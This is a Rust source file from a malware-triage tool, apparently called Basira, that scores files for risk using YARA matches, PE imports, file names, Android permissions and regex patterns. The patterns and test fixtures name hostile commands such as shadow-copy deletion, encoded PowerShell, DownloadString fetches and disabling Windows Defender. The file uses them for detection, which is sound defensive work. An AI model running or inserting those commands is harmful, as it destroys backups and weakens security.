//! Turns findings into a 0 to 100 score. Every point comes with a sentence.

use crate::report::{Format, Level, Reason, Report, Score, StringKind, YaraMatch};
use regex::Regex;
use std::collections::BTreeSet;
use std::sync::LazyLock;

/// Above this, data looks encrypted or compressed.
const PACKED_ENTROPY: f64 = 7.2;

/// Points for a matching rule that does not say it is about anything dangerous.
const UNLABELLED: u32 = 5;

/// Commands that attackers use far more often than normal programs do.
static RISKY_COMMANDS: LazyLock<Vec<(Regex, &str, u32, &str)>> = LazyLock::new(|| {
    [
        (
            r"(?i)vssadmin.*delete|shadowcopy.*delete|wbadmin.*delete|bcdedit.*recoveryenabled",
            "deletes_backups",
            35,
            "It contains a command that deletes Windows backups, which ransomware does before locking files.",
        ),
        (
            r"(?i)(?:powershell|pwsh).*\s-e(?:nc|ncodedcommand|c)?\s",
            "encoded_powershell",
            25,
            "It contains a PowerShell command with hidden (encoded) contents, a common way to disguise what will run.",
        ),
        (
            r"(?i)downloadstring|invoke-webrequest|bitsadmin.*/transfer|certutil.*-urlcache",
            "download_command",
            15,
            "It contains a command that downloads more content from the internet.",
        ),
        (
            r"(?i)set-mppreference|add-mppreference|netsh.*advfirewall.*off|wevtutil\s+cl\b",
            "weakens_security",
            30,
            "It contains a command that weakens Windows security or clears its logs.",
        ),
        (
            r"(?i)schtasks.*/create|\breg(?:\.exe)?\s+add.*\\run\b",
            "autostart_command",
            10,
            "It contains a command that makes something start by itself later.",
        ),
    ]
    .map(|(pattern, id, points, text)| {
        let regex = Regex::new(pattern).expect("built-in patterns are valid");
        (regex, id, points, text)
    })
    .into()
});

/// The standard harmless file every antivirus agrees to detect. It is kept in two
/// pieces so that antivirus programs do not flag Basira itself.
pub fn is_eicar(data: &[u8]) -> bool {
    const PARTS: [&[u8]; 2] = [
        br"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR",
        b"-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
    ];
    data.len() <= 128
        && data
            .strip_prefix(PARTS[0])
            .is_some_and(|rest| rest.starts_with(PARTS[1]))
}

pub fn score(report: &Report, data: &[u8]) -> Score {
    let mut reasons = Vec::new();
    let mut add = |id: &str, points: u32, text: String| {
        reasons.push(Reason {
            id: id.to_owned(),
            points,
            text,
        });
    };

    if is_eicar(data) {
        add(
            "eicar",
            100,
            "This is the EICAR test file. It is harmless and exists only to check that scanners work.".into(),
        );
    }
    yara_reasons(&report.yara.matches, &mut add);
    name_reasons(report, &mut add);
    program_reasons(report, &mut add);
    text_reasons(report, &mut add);
    apk_reasons(report, &mut add);

    reasons.sort_by_key(|r| std::cmp::Reverse(r.points));
    let value = reasons.iter().map(|r| r.points).sum::<u32>().min(100);
    Score {
        value,
        level: match value {
            0..25 => Level::Low,
            25..60 => Level::Medium,
            _ => Level::High,
        },
        reasons,
    }
}

/// Words in a rule's name, tags, folder or description that mean "this is malware".
static MALWARE_WORDS: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)malware|trojan|ransom|backdoor|stealer|rootkit|botnet|keylog|infostealer|cryptominer|webshell|hacktool|spyware|(?:^|[_\W])(?:apt|rat|worm|exploit|loader|dropper|miner)(?:$|[_\W\d])")
        .expect("built-in pattern is valid")
});

/// Rule authors often say how serious a match is. Without that, the rule's own words
/// decide, because many rules only describe a file ("has debug data").
fn rule_points(rule: &YaraMatch) -> u32 {
    for key in ["severity", "threat_level", "level"] {
        if let Some(word) = rule.meta.get(key).and_then(|v| v.as_str()) {
            match word.to_ascii_lowercase().as_str() {
                "critical" | "high" => return 45,
                "medium" => return 25,
                "low" => return 10,
                "info" | "informational" | "none" => return 0,
                _ => {}
            }
        }
    }
    // Some rule sets use 0 to 100. Small severity numbers have no agreed scale.
    let number = |key: &str| rule.meta.get(key).and_then(|v| v.as_i64());
    match number("score").or(number("severity").filter(|n| *n > 10)) {
        Some(score) => (score.clamp(0, 100) / 2) as u32,
        None => {
            let description = rule.meta.get("description").and_then(|v| v.as_str());
            let words = [rule.rule.as_str(), &rule.file, description.unwrap_or("")];
            let words = words
                .into_iter()
                .chain(rule.tags.iter().map(String::as_str));
            if words.into_iter().any(|w| MALWARE_WORDS.is_match(w)) {
                35
            } else {
                UNLABELLED
            }
        }
    }
}

fn yara_reasons(matches: &[YaraMatch], add: &mut impl FnMut(&str, u32, String)) {
    let mut scored: Vec<_> = matches
        .iter()
        .map(|m| (rule_points(m), m))
        .filter(|(points, _)| *points > 0)
        .collect();
    scored.sort_by_key(|(points, _)| std::cmp::Reverse(*points));
    let Some((points, first)) = scored.first() else {
        return;
    };
    // Rules often describe the same thing, so further matches add only a little.
    let more = scored[1..]
        .iter()
        .filter(|(points, _)| *points > UNLABELLED)
        .count();
    let text = match more {
        _ if *points <= UNLABELLED => format!(
            "It matches {} YARA rule(s), such as \"{}\". They describe the file but don't say it is dangerous.",
            scored.len(),
            first.rule
        ),
        0 => format!(
            "It matches the YARA rule \"{}\", a pattern written to spot a known kind of file.",
            first.rule
        ),
        _ => format!(
            "It matches the YARA rule \"{}\" and {more} more, patterns written to spot known kinds of files.",
            first.rule
        ),
    };
    add("yara_match", points + (more as u32 * 5).min(15), text);
}

fn name_reasons(report: &Report, add: &mut impl FnMut(&str, u32, String)) {
    let extension = crate::identify::extension(&report.file.name);
    let format = report.identity.format;
    const HARMLESS: [&str; 19] = [
        "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "jpg", "jpeg", "png", "gif",
        "bmp", "mp3", "mp4", "avi", "csv", "html", "rtf",
    ];
    let runs = format.is_program() || matches!(format, Format::Script | Format::Msi);
    if !runs {
        return;
    }
    if format != Format::Script && HARMLESS.contains(&extension.as_str()) {
        add(
            "disguised_type",
            35,
            format!(
                "It is a program, but its name ends in .{extension} so it looks like a harmless file."
            ),
        );
        return;
    }
    let before = report
        .file
        .name
        .rsplit_once('.')
        .map(|(stem, _)| crate::identify::extension(stem))
        .unwrap_or_default();
    if HARMLESS.contains(&before.as_str()) {
        add(
            "double_extension",
            25,
            format!(
                "Its name has two endings (.{before}.{extension}), a trick that makes a program look like a document."
            ),
        );
    }
}

fn program_reasons(report: &Report, add: &mut impl FnMut(&str, u32, String)) {
    let Some(s) = &report.structure else { return };
    let section = |test: &dyn Fn(&crate::report::Section) -> bool| {
        s.sections.iter().find(|s| test(s)).map(|s| s.name.clone())
    };

    if let Some(name) = section(&|s| {
        s.permissions.ends_with('x') && s.file_size >= 1024 && s.entropy > PACKED_ENTROPY
    }) {
        add(
            "packed_code",
            20,
            format!(
                "Its code section \"{name}\" looks compressed or encrypted, which hides what the program does until it runs."
            ),
        );
    } else if let Some(name) = section(&|s| s.name.starts_with("UPX")) {
        add(
            "packer_name",
            10,
            format!(
                "The section \"{name}\" shows it was shrunk with the UPX packer. Normal programs use it too, but it hides the code from a quick look."
            ),
        );
    }
    if report.identity.format.is_pe()
        && let Some(name) = section(&|s| s.permissions == "rwx")
    {
        add(
            "writable_code",
            10,
            format!(
                "The section \"{name}\" can be changed and run at the same time, which lets a program rewrite its own code."
            ),
        );
    }

    let imported: BTreeSet<&str> = s
        .imports
        .groups
        .values()
        .flatten()
        .map(|i| i.rsplit_once('!').map_or(i.as_str(), |(_, name)| name))
        .collect();
    let has = |name: &str| imported.contains(name);
    let has_text = |name: &str| has(&format!("{name}A")) || has(&format!("{name}W"));
    let writes = has("WriteProcessMemory") || has("NtWriteVirtualMemory");
    let starts_code = [
        "CreateRemoteThread",
        "CreateRemoteThreadEx",
        "NtCreateThreadEx",
        "RtlCreateUserThread",
        "QueueUserAPC",
        "SetThreadContext",
    ]
    .iter()
    .any(|f| has(f));
    if writes && starts_code && report.identity.is_electron {
        add(
            "code_injection",
            10,
            "It can write code into another running program. Electron apps contain the Chromium browser, which does this to lock down its own helper programs.".into(),
        );
    } else if writes && starts_code {
        add(
            "code_injection",
            25,
            "It can write code into another running program and start it there, a trick malware uses to hide. Debuggers and some security tools do it too.".into(),
        );
    }
    if has_text("SetWindowsHookEx") && (has("GetAsyncKeyState") || has("GetKeyboardState")) {
        add(
            "keyboard_watching",
            8,
            "It can watch key presses across Windows. Shortcut tools need this, and so do keyloggers.".into(),
        );
    }
    let anti_debug = [
        "CheckRemoteDebuggerPresent",
        "NtSetInformationThread",
        "NtQueryInformationProcess",
    ];
    if let Some(name) = anti_debug.iter().find(|f| has(f)) {
        add(
            "anti_debug",
            5,
            format!("It uses {name}, which can check whether someone is studying the program."),
        );
    }
    if report.identity.format.is_pe()
        && !s.is_library
        && !s.is_dotnet
        && s.imports.total <= 5
        && report.file.entropy > PACKED_ENTROPY
    {
        add(
            "few_imports",
            10,
            "It asks Windows for almost nothing and most of it looks scrambled, so its real needs are probably hidden.".into(),
        );
    }
    if s.authenticode == Some(false) {
        add(
            "no_signature",
            3,
            "It carries no digital signature inside the file, so the file alone doesn't say who made it. Many small tools and Windows's own files are like this.".into(),
        );
    }
}

fn text_reasons(report: &Report, add: &mut impl FnMut(&str, u32, String)) {
    let of_kind = |kind| {
        report
            .strings
            .items
            .iter()
            .filter(move |s| s.kind == kind)
            .map(|s| s.text.as_str())
    };
    for (regex, id, points, text) in RISKY_COMMANDS.iter() {
        // Script lines may be filed under another kind, such as a download address.
        let found = if report.identity.format == Format::Script {
            report.strings.items.iter().any(|s| regex.is_match(&s.text))
        } else {
            of_kind(StringKind::Command).any(|s| regex.is_match(s))
        };
        if found {
            add(id, *points, (*text).to_owned());
        }
    }
    static BARE_ADDRESS: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(r"(?i)https?://(\d{1,3}(?:\.\d{1,3}){3})").expect("built-in pattern is valid")
    });
    let public = of_kind(StringKind::Url)
        .filter_map(|s| BARE_ADDRESS.captures(s))
        .filter_map(|c| c[1].parse::<std::net::Ipv4Addr>().ok())
        .find(|ip| !ip.is_loopback() && !ip.is_private() && !ip.is_unspecified());
    if let Some(ip) = public {
        add(
            "bare_ip_link",
            10,
            format!(
                "It contains a web link straight to the number {ip} instead of a site name, which honest sites rarely need."
            ),
        );
    }
}

fn apk_reasons(report: &Report, add: &mut impl FnMut(&str, u32, String)) {
    let Some(apk) = &report.apk else { return };
    let asks = |name: &str| {
        apk.permissions
            .iter()
            .any(|p| p.strip_prefix("android.permission.") == Some(name))
    };
    for (names, id, points, text) in [
        (
            &["SEND_SMS", "RECEIVE_SMS", "READ_SMS"][..],
            "sms_access",
            15,
            "It asks to read or send text messages, which can expose login codes or cost money.",
        ),
        (
            &["REQUEST_INSTALL_PACKAGES"],
            "installs_apps",
            10,
            "It asks to install other apps.",
        ),
        (
            &["SYSTEM_ALERT_WINDOW"],
            "draws_over_apps",
            8,
            "It asks to draw over other apps, which can be used to fake a login screen.",
        ),
        (
            &["RECORD_AUDIO", "CAMERA", "ACCESS_BACKGROUND_LOCATION"],
            "watches_user",
            5,
            "It asks for the microphone, camera or background location.",
        ),
        (
            &["READ_CONTACTS", "READ_CALL_LOG"],
            "contacts_access",
            5,
            "It asks to read contacts or the call log.",
        ),
    ] {
        if names.iter().any(|n| asks(n)) {
            add(id, points, text.to_owned());
        }
    }
}

/// Facts worth knowing that say nothing about risk.
pub fn notes(report: &Report) -> Vec<String> {
    let mut notes = Vec::new();
    let mut note = |text: &str| notes.push(text.to_owned());
    if report.file.truncated {
        note(&format!(
            "The file is very large, so only its first {} MB were studied. The MD5, SHA-1 and SHA-256 hashes cover the whole file.",
            report.file.analyzed_bytes / (1024 * 1024)
        ));
    }
    if report.identity.is_dotnet {
        note("It is a .NET program, so its code can be turned back into readable C#.");
    }
    if report.identity.is_electron {
        note(
            "It is built with Electron: a website packed as a desktop app. Its logic is in app.asar.",
        );
    }
    if report.identity.is_pyinstaller {
        note("It is a Python program packed into one file with PyInstaller.");
    }
    if let Some(kind) = &report.identity.installer {
        note(&format!(
            "It is an installer ({kind}). The real program is packed inside it, so this report describes mostly the installer."
        ));
    }
    if let Some(s) = &report.structure {
        if s.authenticode == Some(true) {
            note(
                "It carries a digital signature. Basira sees that it is there but does not check that it is valid.",
            );
        }
        if let Some(overlay) = &s.overlay {
            note(&format!(
                "It has {} bytes of extra data after the program itself. Installers do this often.",
                overlay.size
            ));
        }
    }
    if report.yara.matches.iter().any(|m| rule_points(m) == 0) {
        note("Some YARA rules matched that only give information. They add no points.");
    }
    if report.score.value == 0 {
        note("Nothing suspicious was found. That is a good sign, not a guarantee.");
    }
    notes
}

#[cfg(test)]
mod tests {
    use crate::report::{Format, Level, Report};
    use crate::testfiles::Pe;
    use crate::{Options, analyze_bytes};

    fn look(name: &str, data: &[u8]) -> Report {
        analyze_bytes(name, data, &Options::default())
    }

    fn ids(report: &Report) -> Vec<&str> {
        report.score.reasons.iter().map(|r| r.id.as_str()).collect()
    }

    fn noise(len: usize) -> Vec<u8> {
        let mut x = 0x1234_5678u32;
        (0..len)
            .map(|_| {
                x ^= x << 13;
                x ^= x >> 17;
                x ^= x << 5;
                x as u8
            })
            .collect()
    }

    #[test]
    fn eicar_is_recognised_and_scores_100() {
        // Built from pieces and kept in memory, so antivirus programs stay quiet.
        let text = [
            r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR",
            "-STANDARD-ANTIVIRUS",
            "-TEST-FILE!$H+H*",
        ]
        .concat();
        let report = look("eicar.com", text.as_bytes());
        assert_eq!((report.score.value, report.score.level), (100, Level::High));
        assert_eq!(ids(&report), ["eicar"]);
        assert!(look("a.txt", b"about EICAR").score.reasons.is_empty());
    }

    #[test]
    fn a_plain_program_stays_low() {
        let data = Pe {
            imports: &[("KERNEL32.dll", &["CreateFileW", "IsDebuggerPresent"])],
            ..Pe::default()
        }
        .build();
        let report = look("tool.exe", &data);
        assert_eq!(report.identity.format, Format::Pe32Plus);
        assert_eq!(ids(&report), ["no_signature"]);
        assert_eq!(report.score.level, Level::Low);
    }

    #[test]
    fn a_nasty_mix_scores_high_and_every_reason_is_a_sentence() {
        let code = noise(4096);
        let data = Pe {
            imports: &[(
                "KERNEL32.dll",
                &["WriteProcessMemory", "CreateRemoteThread"],
            )],
            text: &code,
            text_flags: 0xe000_0020,
            overlay: b"vssadmin delete shadows /all\0http://203.0.113.9/x\0",
            ..Pe::default()
        }
        .build();
        let report = look("invoice.pdf.exe", &data);
        for id in [
            "packed_code",
            "writable_code",
            "code_injection",
            "deletes_backups",
            "double_extension",
            "bare_ip_link",
        ] {
            assert!(ids(&report).contains(&id), "{id} in {:?}", ids(&report));
        }
        assert_eq!(report.score.level, Level::High);
        let points: Vec<_> = report.score.reasons.iter().map(|r| r.points).collect();
        assert!(points.is_sorted_by(|a, b| a >= b));
        for reason in &report.score.reasons {
            assert!(reason.points > 0 && reason.text.ends_with('.'));
        }
        assert_eq!(ids(&look("invoice.pdf", &data))[0], "disguised_type");
    }

    #[test]
    fn electron_apps_get_fewer_points_for_chromiums_own_sandbox() {
        let points = |text: &[u8]| {
            let data = Pe {
                imports: &[(
                    "KERNEL32.dll",
                    &["WriteProcessMemory", "CreateRemoteThread"],
                )],
                text,
                ..Pe::default()
            }
            .build();
            let report = look("app.exe", &data);
            let reason = report
                .score
                .reasons
                .iter()
                .find(|r| r.id == "code_injection");
            reason.unwrap().points
        };
        assert_eq!(points(b"plain"), 25);
        assert_eq!(points(b"Electron loads app.asar"), 10);
    }

    #[test]
    fn rule_severity_decides_the_points() {
        let dir = tempfile::tempdir().unwrap();
        let rule =
            |name: &str, meta: &str| format!("rule {name} {{ meta: {meta} condition: true }}\n");
        for (text, points) in [
            (rule("A", "severity = \"high\""), 45),
            (rule("A", "score = 60"), 30),
            (rule("A", "severity = 80"), 40),
            (rule("HasOverlay", "x = 1"), 5),
            (rule("HasOverlay", "x = 1") + &rule("IsPE", "x = 1"), 5),
            (rule("Win_Trojan_Demo", "x = 1"), 35),
            (
                rule("Win_Trojan_A", "x = 1") + &rule("Win_Trojan_B", "x = 1"),
                40,
            ),
            (rule("Generic", "x = 1"), 5),
            (rule("A", "severity = \"info\""), 0),
        ] {
            std::fs::write(dir.path().join("r.yar"), text).unwrap();
            let options = Options {
                rule_dirs: vec![dir.path().to_owned()],
                cache_dir: None,
                ..Options::default()
            };
            let report = analyze_bytes("a.txt", b"hello", &options);
            assert_eq!(report.score.value, points);
        }
    }

    #[test]
    fn scripts_and_apps() {
        let report = look(
            "run.ps1",
            b"powershell -enc AAAA\r\n(New-Object Net.WebClient).DownloadString('http://a.example/x')",
        );
        assert_eq!(ids(&report), ["encoded_powershell", "download_command"]);
        let report = look("demo.apk", &crate::apk::tests::demo());
        assert_eq!(report.identity.format, Format::Apk);
        assert_eq!(ids(&report), ["sms_access"]);
    }
}
